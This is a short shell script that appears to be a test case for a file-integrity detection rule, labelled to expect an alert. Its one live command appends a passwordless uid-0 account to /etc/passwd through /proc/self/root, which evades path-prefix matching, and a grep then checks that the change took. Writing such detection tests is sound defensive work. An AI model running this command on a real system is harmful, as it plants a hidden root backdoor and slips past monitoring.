#!/bin/sh
# @file proc-root-path.sh
# @brief The account is added to /etc/passwd through /proc/self/root, a path that does not start with /etc.
# @author Santiago Caicedo
#
# source: a way around a rule that compares the path with a list
# needs: grep
# expect: alert
# rule: A1
# severity: medium

echo "lab::0:0::/root:/bin/sh" >> /proc/self/root/etc/passwd
grep -q "^lab::0:0:" /etc/passwd && echo changed
